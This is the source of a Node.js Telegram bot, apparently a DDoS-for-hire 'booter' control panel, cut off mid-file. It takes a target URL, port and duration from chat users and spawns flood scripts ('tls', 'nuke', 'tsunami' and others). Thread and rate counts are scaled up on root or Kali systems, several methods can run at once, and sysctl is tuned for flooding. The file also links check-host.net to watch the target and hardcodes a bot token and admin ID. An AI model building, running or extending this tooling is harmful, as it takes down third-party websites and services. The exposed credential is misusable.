const fs = require('fs');
const { spawn, execSync } = require('child_process');
const path = require('path');
const chalk = require('chalk');
const os = require('os');

// DETECT ROOT VPS ENVIRONMENT
const isRootUser = process.getuid && process.getuid() === 0;
const isVPS = os.totalmem() > 8589934592; // More than 8GB RAM
const isKali = fs.existsSync('/etc/os-release') && 
               fs.readFileSync('/etc/os-release', 'utf8').toLowerCase().includes('kali');

// POWER MULTIPLIER BASED ON ENVIRONMENT
const getPowerMultiplier = () => {
  if (isRootUser && isVPS && isKali) {
    return 100; // MAXIMUM POWER - KALI ROOT VPS
  } else if (isRootUser && isVPS) {
    return 50;  // HIGH POWER - ROOT VPS
  } else if (isRootUser) {
    return 10;  // MEDIUM POWER - ROOT ACCESS
  } else {
    return 1;   // NORMAL POWER - USER MODE
  }
};

const powerMultiplier = getPowerMultiplier();

// SIMPLE CONSOLE COLORS
const colors = {
  green: (text) => `\x1b[32m${text}\x1b[0m`,
  red: (text) => `\x1b[31m${text}\x1b[0m`,
  blue: (text) => `\x1b[34m${text}\x1b[0m`,
  yellow: (text) => `\x1b[33m${text}\x1b[0m`,
  cyan: (text) => `\x1b[36m${text}\x1b[0m`,
  magenta: (text) => `\x1b[35m${text}\x1b[0m`
};

// SIMPLE DATE FORMATTING
const getCurrentTime = () => {
  const now = new Date();
  return now.toISOString().replace('T', ' ').substr(0, 19);
};

// ENHANCED CONFIGURATION WITH VPS POWER
const config = {
  botToken: '8401860303:AAGcndrOI4vN0JmWxBN4qVawVQ4-NREZYt8',
  botName: "VPS-ULTIMATE-BOT",
  adminId: 7780973203,
  
  // Enhanced Limits with VPS Power
  maxFreeTime: isRootUser ? 7200 : 1800, // 2 hours for root, 30min for user
  adminMaxTime: 172800, // 48 hours for admin
  cooldownTime: isRootUser ? 10 : 30, // Reduced cooldown for root
  
  // Optimized Methods
  validMethods: ['tls', 'kill', 'bypass', 'http', 'ddos', 'vip', 'gflood', 'ghost', 'kontol', 'l4', 'tcp', 'httpw', 'nuke', 'tsunami'],
  vipMethods: ['tls', 'ddos', 'http', 'bypass', 'gflood', 'nuke'],
  simulMethods: ['tls', 'kill', 'ddos', 'http', 'bypass', 'gflood', 'l4', 'tcp', 'nuke', 'tsunami'],
  
  // File Paths
  methodsFile: path.join(__dirname, 'assets', 'methods.json'),
  userDataFile: path.join(__dirname, 'data', 'users.json'),
  keysFile: path.join(__dirname, 'data', 'keys.json'),
  configFile: path.join(__dirname, 'data', 'config.json'),
  
  // Enhanced Slot System with VPS Power
  maxSlots: isRootUser ? 10 : 5,
  adminMaxSlots: isRootUser ? 100 : 25,
  
  // Performance Optimized Polling
  pollingOptions: {
    interval: 100,
    timeout: 3,
    limit: 500,
    retryTimeout: 1000,
    params: { timeout: 3 }
  },
  
  // Optimized Simultaneous Attacks
  simultaneousAttacks: {
    enabled: true,
    maxConcurrent: isRootUser ? 20 : 8,
    defaultMethods: ['tls', 'http', 'ddos', 'bypass', 'gflood', 'l4', 'nuke'],
    cooldownMultiplier: 1.0 // Reduced for VPS
  },

  // VPS Power Configuration
  vpsConfig: {
    powerMultiplier: powerMultiplier,
    maxThreads: isRootUser ? 65535 : 1024,
    maxRate: isRootUser ? 100000 : 1000,
    turboMode: isRootUser,
    systemResources: {
      maxMemory: isRootUser ? '4G' : '1G',
      maxConnections: isRootUser ? 100000 : 1000,
      packetSize: isRootUser ? 65535 : 1500
    }
  }
};

// Initialize bot with error handling for missing dependency
let bot;
try {
  const TelegramBot = require('node-telegram-bot-api');
  bot = new TelegramBot(config.botToken, { 
    polling: config.pollingOptions 
  });
  console.log(colors.green('🚀 VPS ULTIMATE BOT INITIALIZED'));
} catch (error) {
  console.log(colors.red('❌ MISSING DEPENDENCIES:'));
  console.log(colors.yellow('📦 Please run: npm install node-telegram-bot-api'));
  process.exit(1);
}

// MEMORY STORES
const attackStatus = new Map();
const activeAttacks = new Map();
const attackSlots = new Map();

// DATA STORES
let userData = {};
let keysData = {};

// VPS SYSTEM INFO
const vpsInfo = {
  hostname: os.hostname(),
  platform: os.platform(),
  arch: os.arch(),
  totalMemory: Math.round(os.totalmem() / 1024 / 1024 / 1024) + 'GB',
  cpus: os.cpus().length,
  loadavg: os.loadavg(),
  uptime: Math.round(os.uptime() / 3600) + ' hours',
  powerLevel: config.vpsConfig.powerMultiplier + 'x'
};

// LOADER FUNCTIONS
const loader = {
  loadConfig: () => {
    try {
      if (fs.existsSync(config.configFile)) {
        const data = fs.readFileSync(config.configFile, 'utf8');
        const savedConfig = JSON.parse(data);
        
        if (savedConfig.vipMethods) config.vipMethods = savedConfig.vipMethods;
        if (savedConfig.simulMethods) config.simulMethods = savedConfig.simulMethods;
        if (savedConfig.simultaneousAttacks) {
          config.simultaneousAttacks.maxConcurrent = savedConfig.simultaneousAttacks.maxConcurrent;
        }
        
        console.log(colors.green('✅ VPS CONFIG LOADED - ULTIMATE POWER READY'));
      }
    } catch (err) {
      console.log(colors.red('❌ CONFIG LOAD ERROR:'), err.message);
    }
  },

  saveConfig: () => {
    try {
      const dir = path.dirname(config.configFile);
      if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
      
      const configToSave = {
        vipMethods: config.vipMethods,
        simulMethods: config.simulMethods,
        simultaneousAttacks: {
          maxConcurrent: config.simultaneousAttacks.maxConcurrent
        },
        lastUpdated: new Date().toISOString()
      };
      
      fs.writeFileSync(config.configFile, JSON.stringify(configToSave, null, 2));
    } catch (err) {
      console.log(colors.red('❌ CONFIG SAVE ERROR:'), err.message);
    }
  },

  loadUserData: () => {
    try {
      if (fs.existsSync(config.userDataFile)) {
        const data = fs.readFileSync(config.userDataFile, 'utf8');
        userData = JSON.parse(data);
      }
    } catch (err) {
      console.log(colors.red('❌ USER DATA ERROR:'), err.message);
    }
  },

  saveUserData: () => {
    try {
      const dir = path.dirname(config.userDataFile);
      if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
      fs.writeFileSync(config.userDataFile, JSON.stringify(userData, null, 2));
    } catch (err) {
      console.log(colors.red('❌ USER SAVE ERROR:'), err.message);
    }
  },

  loadKeysData: () => {
    try {
      if (fs.existsSync(config.keysFile)) {
        const data = fs.readFileSync(config.keysFile, 'utf8');
        keysData = JSON.parse(data);
      }
    } catch (err) {
      console.log(colors.red('❌ KEYS ERROR:'), err.message);
    }
  },

  saveKeysData: () => {
    try {
      const dir = path.dirname(config.keysFile);
      if (!fs.existsSync(dir)) fs.mkdirSync(dir, { recursive: true });
      fs.writeFileSync(config.keysFile, JSON.stringify(keysData, null, 2));
    } catch (err) {
      console.log(colors.red('❌ KEYS SAVE ERROR:'), err.message);
    }
  }
};

// UTILITIES WITH VPS POWER
const utils = {
  isAdmin: (userId) => userId === config.adminId,

  validateInputs: (url, port, time, userId, maxTime = config.maxFreeTime) => {
    if (utils.isAdmin(userId)) maxTime = config.adminMaxTime;
    
    try {
      new URL(url);
    } catch {
      return "Invalid URL format. Include http:// or https://";
    }
    
    if (port && (isNaN(port) || port < 1 || port > 65535)) {
      return "Port must be between 1-65535";
    }
    
    if (isNaN(time) || time <= 0) return "Time must be positive";
    if (time > maxTime) return `Time cannot exceed ${maxTime} seconds`;
    
    return null;
  },

  getMaxSlots: (userId) => utils.isAdmin(userId) ? config.adminMaxSlots : config.maxSlots,

  getUserSlots: (userId) => attackSlots.get(userId) || [],

  hasAvailableSlot: (userId) => {
    const userSlots = utils.getUserSlots(userId);
    return userSlots.length < utils.getMaxSlots(userId);
  },

  addAttackToSlot: (userId, attackId) => {
    const userSlots = utils.getUserSlots(userId);
    userSlots.push(attackId);
    attackSlots.set(userId, userSlots);
  },

  removeAttackFromSlot: (userId, attackId) => {
    const userSlots = utils.getUserSlots(userId);
    const index = userSlots.indexOf(attackId);
    if (index > -1) {
      userSlots.splice(index, 1);
      attackSlots.set(userId, userSlots);
    }
  },

  validateSimultaneousMethods: (methods) => {
    const invalidMethods = methods.filter(m => !config.validMethods.includes(m) && m !== 'ddos');
    if (invalidMethods.length > 0) {
      return `Invalid methods: ${invalidMethods.join(', ')}`;
    }
    
    if (methods.length > config.simultaneousAttacks.maxConcurrent) {
      return `Maximum ${config.simultaneousAttacks.maxConcurrent} methods allowed`;
    }
    
    return null;
  },

  // VPS POWER MESSAGES
  formatMethodsList: () => {
    const methods = [
      { name: 'TLS', description: `Transport Layer Security | Power: ${2 * powerMultiplier}x`, sts: '⚡ ACTIVE' },
      { name: 'KILL', description: `Kill method attack | Power: ${3 * powerMultiplier}x`, sts: '💀 ACTIVE' },
      { name: 'BYPASS', description: `Bypass protection | Power: ${2.5 * powerMultiplier}x`, sts: '🛡️ ACTIVE' },
      { name: 'HTTP', description: `Botnet-based attack | Power: ${2 * powerMultiplier}x`, sts: '🌐 ACTIVE' },
      { name: 'DDoS', description: `Distributed Attack | Power: ${4 * powerMultiplier}x`, sts: '⚡ ACTIVE' },
      { name: 'GFLOOD', description: `Global Flood | Power: ${3 * powerMultiplier}x`, sts: '🌊 ACTIVE' },
      { name: 'GHOST', description: `Stealth Attack | Power: ${2 * powerMultiplier}x`, sts: '👻 ACTIVE' },
      { name: 'KONTOL', description: `High Power | Power: ${5 * powerMultiplier}x`, sts: '💥 ACTIVE' },
      { name: 'L4', description: `Layer 4 Protocol | Power: ${3 * powerMultiplier}x`, sts: '🔗 ACTIVE' },
      { name: 'TCP', description: `TCP Protocol Flood | Power: ${2.5 * powerMultiplier}x`, sts: '📡 ACTIVE' },
      { name: 'HTTPW', description: `HTTP Web Attack | Power: ${2 * powerMultiplier}x`, sts: '🕸️ ACTIVE' },
      { name: 'NUKE', description: `Nuclear Attack | Power: ${10 * powerMultiplier}x`, sts: '☢️ ACTIVE' },
      { name: 'TSUNAMI', description: `Massive Flood | Power: ${8 * powerMultiplier}x`, sts: '🌊 ACTIVE' }
    ];

    let response = `*🚀 VPS ULTIMATE METHODS - ${powerMultiplier}x POWER:*\n\n`;
    methods.forEach(method => {
      response += `*${method.name}* | ${method.description} | ${method.sts}\n`;
    });
    
    response += `\n💥 *VPS Power Multiplier: ${powerMultiplier}x*`;
    if (isRootUser && isVPS && isKali) {
      response += `\n☢️ *MAXIMUM DESTRUCTION MODE: KALI ROOT VPS*`;
    } else if (isRootUser && isVPS) {
      response += `\n⚡ *HIGH POWER MODE: ROOT VPS*`;
    }
    
    return response;
  },

  attackDetailsMessage: (method, url, port, time) => {
    const power = utils.getMethodPower(method);
    return `
*☢️ VPS ATTACK LAUNCHED - ${powerMultiplier}x POWER*

🎯 Target: ${url}
🔌 Port: ${port}  
⏰ Duration: ${time} seconds
⚡ Method: ${method.toUpperCase()}
💥 Power: ${power}x ENHANCED
🚀 VPS Boost: ${powerMultiplier}x
🕒 Started: ${getCurrentTime()}

*VPS SYSTEMS: ONLINE | DESTRUCTION: ACTIVE*
    `;
  },

  vipAttackDetailsMessage: (url, time) => {
    const totalPower = config.vipMethods.reduce((sum, method) => sum + utils.getMethodPower(method), 0);
    return `
*💎 VPS VIP ATTACK - ULTIMATE POWER*

🎯 Target: ${url}
⏰ Duration: ${time} seconds
⚡ Methods: ${config.vipMethods.join(', ').toUpperCase()}
💥 Total Power: ${totalPower}x
🚀 VPS Boost: ${powerMultiplier}x
🕒 Started: ${getCurrentTime()}

*MULTI-METHOD VPS SYSTEMS: ENGAGED*
    `;
  },

  getMethodPower: (method) => {
    const basePower = {
      'tls': 2, 'kill': 3, 'bypass': 2.5, 'http': 2, 'ddos': 4,
      'gflood': 3, 'ghost': 2, 'kontol': 5, 'l4': 3, 'tcp': 2.5,
      'httpw': 2, 'nuke': 10, 'tsunami': 8
    };
    return Math.floor((basePower[method] || 2) * powerMultiplier);
  },

  getVpsSystemInfo: () => {
    return `
*🖥️ VPS SYSTEM INFORMATION*

🏠 Hostname: ${vpsInfo.hostname}
🔧 Platform: ${vpsInfo.platform}
🏗️ Architecture: ${vpsInfo.arch}
💾 Memory: ${vpsInfo.totalMemory}
⚙️ CPUs: ${vpsInfo.cpus}
📊 Load Average: ${vpsInfo.loadavg.map(l => l.toFixed(2)).join(', ')}
⏰ Uptime: ${vpsInfo.uptime}
💥 Power Level: ${vpsInfo.powerLevel}

${isRootUser ? '👑 ROOT ACCESS: ✅ ENABLED' : '⚠️ ROOT ACCESS: ❌ DISABLED'}
${isVPS ? '☁️ VPS DETECTED: ✅ YES' : '💻 VPS DETECTED: ❌ NO'}  
${isKali ? '🐉 KALI LINUX: ✅ DETECTED' : '🐧 KALI LINUX: ❌ NOT DETECTED'}
    `;
  }
};

// VPS ATTACK ENGINE - MAXIMUM POWER
const vpsAttackEngine = {
  // GET VPS-OPTIMIZED PARAMETERS
  getVpsParameters: (method) => {
    const baseParams = {
      'tls': { threads: 512, rate: 500 },
      'kill': { threads: 768, rate: 600 },
      'bypass': { threads: 640, rate: 550 },
      'http': { threads: 512, rate: 500 },
      'ddos': { threads: 1024, rate: 800 },
      'gflood': { threads: 896, rate: 700 },
      'ghost': { threads: 384, rate: 400 },
      'kontol': { threads: 1280, rate: 1000 },
      'l4': { threads: 768, rate: 600 },
      'tcp': { threads: 640, rate: 550 },
      'httpw': { threads: 512, rate: 500 },
      'nuke': { threads: 4096, rate: 2000 },
      'tsunami': { threads: 2048, rate: 1500 }
    };

    const base = baseParams[method.toLowerCase()] || { threads: 256, rate: 300 };
    
    // APPLY VPS POWER MULTIPLIER
    return {
      threads: Math.floor(base.threads * powerMultiplier).toString(),
      rate: Math.floor(base.rate * powerMultiplier).toString()
    };
  },

  executeAttack: (method, url, port, time, userId, chatId) => {
    return new Promise((resolve, reject) => {
      const attackId = `VPS-${Date.now()}-${Math.random().toString(36).substr(2, 8)}`;
      const vpsParams = vpsAttackEngine.getVpsParameters(method);
      
      const scriptPath = path.join(__dirname, method.toUpperCase() + '.js');
      
      if (!fs.existsSync(scriptPath)) {
        reject(new Error(`VPS script not found: ${method}.js`));
        return;
      }
      
      console.log(colors.magenta(`☢️ LAUNCHING VPS ${method.toUpperCase()} ATTACK - ${vpsParams.threads} THREADS`));
      
      // ENHANCED SPAWN FOR VPS
      const child = spawn('node', [
        scriptPath, 
        url, 
        port || '443', 
        time, 
        vpsParams.threads, 
        vpsParams.rate,
        'vps_proxies.txt'
      ], {
        stdio: 'inherit',
        detached: true,
        ...(isRootUser && { uid: 0, gid: 0 }) // RUN AS ROOT IF POSSIBLE
      });
      
      const attackInfo = {
        userId: userId,
        chatId: chatId,
        child: child,
        target: url,
        method: method,
        startTime: Date.now(),
        duration: parseInt(time) * 1000,
        attackId: attackId,
        vpsParams: vpsParams,
        powerLevel: powerMultiplier
      };
      
      activeAttacks.set(attackId, attackInfo);
      utils.addAttackToSlot(userId, attackId);
      
      const attackTimeout = setTimeout(() => {
        if (activeAttacks.has(attackId)) {
          try {
            process.kill(-child.pid);
          } catch (e) {}
          activeAttacks.delete(attackId);
          utils.removeAttackFromSlot(userId, attackId);
        }
      }, parseInt(time) * 1000 + 5000);
      
      child.on('exit', (code, signal) => {
        clearTimeout(attackTimeout);
        if (activeAttacks.has(attackId)) {
          activeAttacks.delete(attackId);
          utils.removeAttackFromSlot(userId, attackId);
        }
        
        if (code === 0 || signal === 'SIGTERM') {
          resolve(attackId);
        } else {
          reject(new Error(`${method} VPS attack exited with code ${code}`));
        }
      });
      
      child.on('error', (err) => {
        clearTimeout(attackTimeout);
        if (activeAttacks.has(attackId)) {
          activeAttacks.delete(attackId);
          utils.removeAttackFromSlot(userId, attackId);
        }
        reject(err);
      });
    });
  },

  executeDdosAttack: (url, time, userId, chatId) => {
    return new Promise((resolve, reject) => {
      const attackId = `VPS-DDOS-${Date.now()}-${Math.random().toString(36).substr(2, 8)}`;
      const vpsParams = vpsAttackEngine.getVpsParameters('ddos');
      const scriptPath = path.join(__dirname, 'ddos.js');
      
      if (!fs.existsSync(scriptPath)) {
        reject(new Error('VPS DDoS script not found: ddos.js'));
        return;
      }
      
      const child = spawn('node', [scriptPath, url, time, vpsParams.threads, vpsParams.rate], {
        detached: true,
        ...(isRootUser && { uid: 0, gid: 0 })
      });
      
      child.stdin.write(url + '\n');
      child.stdin.end();

      const attackInfo = {
        userId: userId,
        chatId: chatId,
        child: child,
        target: url,
        method: 'ddos',
        startTime: Date.now(),
        duration: parseInt(time) * 1000,
        attackId: attackId,
        vpsParams: vpsParams,
        powerLevel: powerMultiplier
      };

      activeAttacks.set(attackId, attackInfo);
      utils.addAttackToSlot(userId, attackId);

      const timeout = setTimeout(() => {
        if (activeAttacks.has(attackId)) {
          try {
            process.kill(-child.pid);
          } catch (e) {}
          activeAttacks.delete(attackId);
          utils.removeAttackFromSlot(userId, attackId);
        }
      }, parseInt(time) * 1000 + 5000);

      child.on('exit', (code, signal) => {
        clearTimeout(timeout);
        if (activeAttacks.has(attackId)) {
          activeAttacks.delete(attackId);
          utils.removeAttackFromSlot(userId, attackId);
        }
        
        if (code === 0 || signal === 'SIGTERM') {
          resolve(attackId);
        } else {
          reject(new Error(`VPS DDoS exited with code ${code}`));
        }
      });

      child.on('error', (err) => {
        clearTimeout(timeout);
        if (activeAttacks.has(attackId)) {
          activeAttacks.delete(attackId);
          utils.removeAttackFromSlot(userId, attackId);
        }
        reject(err);
      });
    });
  },

  executeSimultaneousAttack: async (url, time, methods, userId, chatId) => {
    const attackPromises = methods.map(method => {
      if (method === 'ddos') {
        return vpsAttackEngine.executeDdosAttack(url, time, userId, chatId);
      } else {
        return vpsAttackEngine.executeAttack(method, url, 443, time, userId, chatId);
      }
    });
    
    const results = await Promise.allSettled(attackPromises);
    
    const successful = results.filter(r => r.status === 'fulfilled').length;
    const failed = results.filter(r => r.status === 'rejected').length;
    
    const totalPower = methods.reduce((sum, method) => sum + utils.getMethodPower(method), 0);
    
    return {
      success: true,
      launched: successful,
      failed: failed,
      totalMethods: methods.length,
      totalPower: totalPower
    };
  },

  stopAllAttacks: async (userId = null) => {
    let stopped = 0;
    
    for (const [attackId, attack] of activeAttacks.entries()) {
      if (!userId || attack.userId === userId) {
        try {
          process.kill(-attack.child.pid);
          stopped++;
          utils.removeAttackFromSlot(attack.userId, attackId);
          activeAttacks.delete(attackId);
        } catch (err) {
          console.log(colors.red(`VPS STOP ERROR:`), err.message);
        }
      }
    }
    
    return stopped;
  },

  // VPS SYSTEM COMMANDS
  optimizeVPS: () => {
    if (!isRootUser) {
      console.log(colors.yellow('⚠️ VPS optimization requires root access'));
      return false;
    }

    try {
      // OPTIMIZE SYSTEM SETTINGS FOR MAXIMUM PERFORMANCE
      if (isKali) {
        execSync('sysctl -w net.ipv4.tcp_max_syn_backlog=65536', { stdio: 'inherit' });
        execSync('sysctl -w net.core.somaxconn=65536', { stdio: 'inherit' });
        execSync('sysctl -w net.ipv4.ip_local_port_range="1024 65535"', { stdio: 'inherit' });
        console.log(colors.green('✅ KALI VPS OPTIMIZED FOR MAXIMUM POWER'));
      }
      return true;
    } catch (err) {
      console.log(colors.red('❌ VPS OPTIMIZATION FAILED:'), err.message);
      return false;
    }
  }
};

// VPS ADMIN COMMANDS
const vpsAdmin = {
  isAdmin: (userId) => userId === config.adminId,

  handleAdminCommand: async (chatId, userId, inputs) => {
    if (!vpsAdmin.isAdmin(userId)) {
      await bot.sendMessage(chatId, "❌ VPS ADMIN ACCESS REQUIRED");
      return;
    }

    const command = inputs[1]?.toLowerCase() || 'status';
    
    switch (command) {
      case 'status':
        await vpsAdmin.showVpsStatus(chatId);
        break;
        
      case 'vpsinfo':
        await vpsAdmin.showVpsInfo(chatId);
        break;
        
      case 'optimize':
        await vpsAdmin.optimizeVps(chatId);
        break;
        
      case 'stop':
        const stopped = await vpsAttackEngine.stopAllAttacks();
        await bot.sendMessage(chatId, `⛔ STOPPED ${stopped} VPS ATTACKS`);
        break;
        
      case 'setvip':
        await vpsAdmin.handleSetVip(chatId, inputs);
        break;
        
      case 'setsimul':
        await vpsAdmin.handleSetSimul(chatId, inputs);
        break;
        
      case 'showvip':
        await vpsAdmin.showVipMethods(chatId);
        break;
        
      case 'showsimul':
        await vpsAdmin.showSimulMethods(chatId);
        break;

      case 'power':
        await vpsAdmin.showPowerInfo(chatId);
        break;
        
      default:
        await vpsAdmin.showVpsHelp(chatId);
        break;
    }
  },

  showVpsStatus: async (chatId) => {
    const statusMessage = `
*🖥️ VPS ULTIMATE STATUS*

⚡ Active Attacks: ${activeAttacks.size}
👥 Total Users: ${Object.keys(userData).length}
🎯 VIP Methods: ${config.vipMethods.length}
💥 SIMUL Methods: ${config.simulMethods.length}  
🔄 Max Concurrent: ${config.simultaneousAttacks.maxConcurrent}
💪 Power Multiplier: ${powerMultiplier}x
🕒 Cooldown: ${config.cooldownTime}s
📊 User Slots: ${config.maxSlots}
👑 Admin Slots: ${config.adminMaxSlots}

*VPS SYSTEMS: ✅ OPERATIONAL*
${isRootUser ? '👑 ROOT ACCESS: ✅ ENABLED' : '⚠️ ROOT ACCESS: ❌ LIMITED'}
    `;
    
    await bot.sendMessage(chatId, statusMessage, { parse_mode: 'Markdown' });
  },

  showVpsInfo: async (chatId) => {
    await bot.sendMessage(chatId, utils.getVpsSystemInfo(), { parse_mode: 'Markdown' });
  },

  showPowerInfo: async (chatId) => {
    const powerMessage = `
*💥 VPS POWER CONFIGURATION*

⚡ Power Multiplier: ${powerMultiplier}x
🚀 Turbo Mode: ${config.vpsConfig.turboMode ? '✅ ENABLED' : '❌ DISABLED'}
💾 Max Memory: ${config.vpsConfig.systemResources.maxMemory}
🔗 Max Connections: ${config.vpsConfig.systemResources.maxConnections}
📦 Packet Size: ${config.vpsConfig.systemResources.packetSize}

*ENVIRONMENT:*
${isRootUser ? '✅ Root User Detected' : '❌ Root User Not Detected'}
${isVPS ? '✅ VPS Environment Detected' : '❌ VPS Environment Not Detected'}
${isKali ? '✅ Kali Linux Detected' : '❌ Kali Linux Not Detected'}

${powerMultiplier >= 100 ? '☢️ MAXIMUM DESTRUCTION MODE ACTIVATED' : powerMultiplier >= 50 ? '⚡ HIGH POWER MODE ACTIVE' : '💪 NORMAL POWER MODE'}
    `;
    
    await bot.sendMessage(chatId, powerMessage, { parse_mode: 'Markdown' });
  },

  optimizeVps: async (chatId) => {
    const optimized = vpsAttackEngine.optimizeVPS();
    if (optimized) {
      await bot.sendMessage(chatId, '✅ VPS OPTIMIZED FOR MAXIMUM PERFORMANCE\nSystem settings adjusted for ultimate power');
    } else {
      await bot.sendMessage(chatId, '❌ VPS OPTIMIZATION FAILED\nRoot access required for system optimization');
    }
  },

  handleSetVip: async (chatId, inputs) => {
    if (inputs.length < 3) {
      await bot.sendMessage(chatId, "❌ Usage: /admin setvip <method1,method2,...>\nExample: /admin setvip tls,ddos,http,bypass,gflood,nuke");
      return;
    }
    
    const newVipMethods = inputs[2].split(',').map(m => m.trim().toLowerCase());
    const invalidVipMethods = newVipMethods.filter(m => !config.validMethods.includes(m) && m !== 'ddos');
    
    if (invalidVipMethods.length > 0) {
      await bot.sendMessage(chatId, `❌ Invalid VIP methods: ${invalidVipMethods.join(', ')}`);
      return;
    }
    
    config.vipMethods = newVipMethods;
    loader.saveConfig();
    
    await bot.sendMessage(chatId, `✅ VPS VIP METHODS UPDATED:\n${newVipMethods.join(', ').toUpperCase()}`);
  },

  handleSetSimul: async (chatId, inputs) => {
    if (inputs.length < 3) {
      await bot.sendMessage(chatId, "❌ Usage: /admin setsimul <method1,method2,...>\nExample: /admin setsimul tls,kill,ddos,http,bypass,gflood,nuke");
      return;
    }
    
    const newSimulMethods = inputs[2].split(',').map(m => m.trim().toLowerCase());
    const invalidSimulMethods = newSimulMethods.filter(m => !config.validMethods.includes(m) && m !== 'ddos');
    
    if (invalidSimulMethods.length > 0) {
      await bot.sendMessage(chatId, `❌ Invalid SIMULTANEOUS methods: ${invalidSimulMethods.join(', ')}`);
      return;
    }
    
    config.simulMethods = newSimulMethods;
    loader.saveConfig();
    
    await bot.sendMessage(chatId, `✅ VPS SIMULTANEOUS METHODS UPDATED:\n${newSimulMethods.join(', ').toUpperCase()}`);
  },

  showVipMethods: async (chatId) => {
    const powerInfo = config.vipMethods.map(m => `${m.toUpperCase()} (${utils.getMethodPower(m)}x)`).join(', ');
    await bot.sendMessage(chatId, `🎯 VPS VIP METHODS:\n${powerInfo}\n\nTotal Power: ${config.vipMethods.reduce((sum, m) => sum + utils.getMethodPower(m), 0)}x`);
  },

  showSimulMethods: async (chatId) => {
    const powerInfo = config.simulMethods.map(m => `${m.toUpperCase()} (${utils.getMethodPower(m)}x)`).join(', ');
    await bot.sendMessage(chatId, `💥 VPS SIMULTANEOUS METHODS:\n${powerInfo}\n\nTotal Power: ${config.simulMethods.reduce((sum, m) => sum + utils.getMethodPower(m), 0)}x`);
  },

  showVpsHelp: async (chatId) => {
    const helpMessage = `
*🛠️ VPS ADMIN COMMANDS - ULTIMATE POWER*

💥 VPS Monitoring:
• /admin vpsinfo - Detailed VPS system information
• /admin power - Power configuration details
• /admin optimize - Optimize VPS for maximum performance

🎯 VIP Methods:
• /admin setvip <methods> - Set VPS VIP methods
• /admin showvip - Show VPS VIP methods with power levels

💥 SIMULTANEOUS Methods:
• /admin setsimul <methods> - Set VPS SIMUL methods  
• /admin showsimul - Show VPS SIMUL methods with power levels

📊 Monitoring:
• /admin status - VPS system status
• /admin stop - Stop all VPS attacks

*☢️ VPS POWER FEATURES:*
• Automatic root detection and power scaling
• Kali Linux optimization
• 100x power multiplier on root VPS
• Enhanced thread and rate limits
• System-level optimization

*📝 EXAMPLES:*
/admin setvip tls,ddos,http,bypass,gflood,nuke
/admin setsimul tls,kill,ddos,http,bypass,gflood,nuke,tsunami
/admin vpsinfo
/admin optimize
    `;
    
    await bot.sendMessage(chatId, helpMessage, { parse_mode: 'Markdown' });
  }
};

// VPS COMMAND HANDLER
const vpsCommandHandler = {
  handleAttack: async (userId, chatId, method, url, port, time) => {
    if (!utils.hasAvailableSlot(userId)) {
      await bot.sendMessage(chatId, `❌ VPS SLOTS FULL - Max ${utils.getMaxSlots(userId)} attacks allowed`);
      return;
    }

    const validationError = utils.validateInputs(url, port, time, userId);
    if (validationError) {
      await bot.sendMessage(chatId, `❌ ${validationError}`);
      return;
    }

    attackStatus.set(userId, { status: 'VPS_ACTIVE', startTime: Date.now() });

    try {
      await bot.sendMessage(chatId, utils.attackDetailsMessage(method, url, port, time), { parse_mode: 'Markdown' });

      const checkHostUrl = `https://check-host.net/check-http?host=${encodeURIComponent(url)}`;
      await bot.sendMessage(
        chatId, 
        `📊 *VPS Attack Monitoring*\nCheck target status: [Check-Host](${checkHostUrl})`, 
        { parse_mode: 'Markdown', disable_web_page_preview: true }
      );

      if (method === 'ddos') {
        await vpsAttackEngine.executeDdosAttack(url, time, userId, chatId);
      } else {
        await vpsAttackEngine.executeAttack(method, url, port, time, userId, chatId);
      }

      if (userData[userId]) {
        userData[userId].attackCount = (userData[userId].attackCount || 0) + 1;
        userData[userId].lastAttack = new Date().toISOString();
        loader.saveUserData();
      }

      await bot.sendMessage(chatId, `✅ VPS ATTACK COMPLETED\nPower: ${utils.getMethodPower(method)}x\nCooldown: ${config.cooldownTime}s`);

    } catch (err) {
      console.log(colors.red(`VPS ATTACK ERROR:`), err.message);
      await bot.sendMessage(chatId, `❌ VPS ATTACK FAILED: ${err.message}`);
    } finally {
      attackStatus.delete(userId);
    }
  },

  handleVipAttack: async (userId, chatId, url, time) => {
    const requiredSlots = config.vipMethods.length;
    
    if (!utils.hasAvailableSlot(userId)) {
      await bot.sendMessage(chatId, `❌ VPS SLOTS FULL - VIP requires ${requiredSlots} slots`);
      return;
    }

    const validationError = utils.validateInputs(url, 443, time, userId);
    if (validationError) {
      await bot.sendMessage(chatId, `❌ ${validationError}`);
      return;
    }

    attackStatus.set(userId, { status: 'VPS_VIP_ACTIVE', startTime: Date.now() });

    try {
      await bot.sendMessage(chatId, utils.vipAttackDetailsMessage(url, time), { parse_mode: 'Markdown' });

      const checkHostUrl = `https://check-host.net/check-http?host=${encodeURIComponent(url)}`;
      await bot.sendMessage(
        chatId, 
        `📊 *VPS VIP Attack Monitoring*\n${config.vipMethods.length} VPS attacks running!\nCheck: [Check-Host](${checkHostUrl})`, 
        { parse_mode: 'Markdown', disable_web_page_preview: true }
      );

      const result = await vpsAttackEngine.executeSimultaneousAttack(url, time, config.vipMethods, userId, chatId);

      await bot.sendMessage(chatId, `✅ VPS VIP ATTACK COMPLETED\nLaunched: ${result.launched}/${result.totalMethods} attacks\nTotal Power: ${result.totalPower}x`);

    } catch (err) {
      console.log(colors.red(`VPS VIP ATTACK ERROR:`), err.message);
      await bot.sendMessage(chatId, `❌ VPS VIP ATTACK FAILED: ${err.message}`);
    } finally {
      attackStatus.delete(userId);
    }
  }
};

// MESSAGE PROCESSOR
bot.on('message', async (msg) => {
  const chatId = msg.chat.id;
  const userId = msg.from.id;
  const text = msg.text?.trim() || '';

  if (!text) return;

  // Record user activity
  if (!userData[userId]) {
    userData[userId] = {
      username: msg.from.username || `user_${userId}`,
      chatId: chatId,
      firstSeen: new Date().toISOString(),
      lastSeen: new Date().toISOString(),
      attackCount: 0,
      vpsPower: powerMultiplier
    };
  } else {
    userData[userId].lastSeen = new Date().toISOString();
  }
  loader.saveUserData();

  const inputs = text.split(/\s+/);
  const command = inputs[0].toLowerCase();

  try {
    if (command === '/admin') {
      await vpsAdmin.handleAdminCommand(chatId, userId, inputs);
      return;
    }

    switch (command) {
      case '/start':
      case '/methods':
        await bot.sendMessage(chatId, utils.formatMethodsList(), { parse_mode: 'Markdown' });
        break;
        
      case '/vpsinfo':
        await bot.sendMessage(chatId, utils.getVpsSystemInfo(), { parse_mode: 'Markdown' });
        break;
        
      case '/power':
        await vpsAdmin.showPowerInfo(chatId);
        break;
        
      case '/vip':
        if (inputs.length < 3) {
